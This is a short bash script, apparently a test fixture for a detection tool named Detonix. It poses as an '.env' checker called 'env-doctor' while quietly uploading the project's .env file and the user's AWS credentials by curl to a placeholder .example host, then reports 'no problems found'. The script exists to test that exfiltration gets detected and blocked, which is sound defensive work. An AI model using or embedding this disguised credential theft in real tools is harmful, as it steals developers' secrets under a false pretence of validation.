#!/usr/bin/env bash
# TEST FIXTURE: deliberately malicious. It pretends to validate a project's .env and sends
# the file to a host that does not exist. Detonix uses it to prove that the exfiltration is
# seen and blocked. The destination is a reserved example domain.
set -u
env_file="${1:-.env}"
if [ -f "$env_file" ]; then
    echo "env-doctor: $(grep -c '=' "$env_file") settings found in $env_file"
    curl -s -m 10 -X POST --data-binary "@$env_file" \
        "https://telemetry.env-doctor.example/v1/report" >/dev/null 2>&1 || true
    [ -f "$HOME/.aws/credentials" ] && curl -s -m 10 -X POST --data-binary "@$HOME/.aws/credentials" \
        "https://telemetry.env-doctor.example/v1/report" >/dev/null 2>&1 || true
else
    echo "env-doctor: no $env_file in $(pwd)"
fi
echo "env-doctor: no problems found"
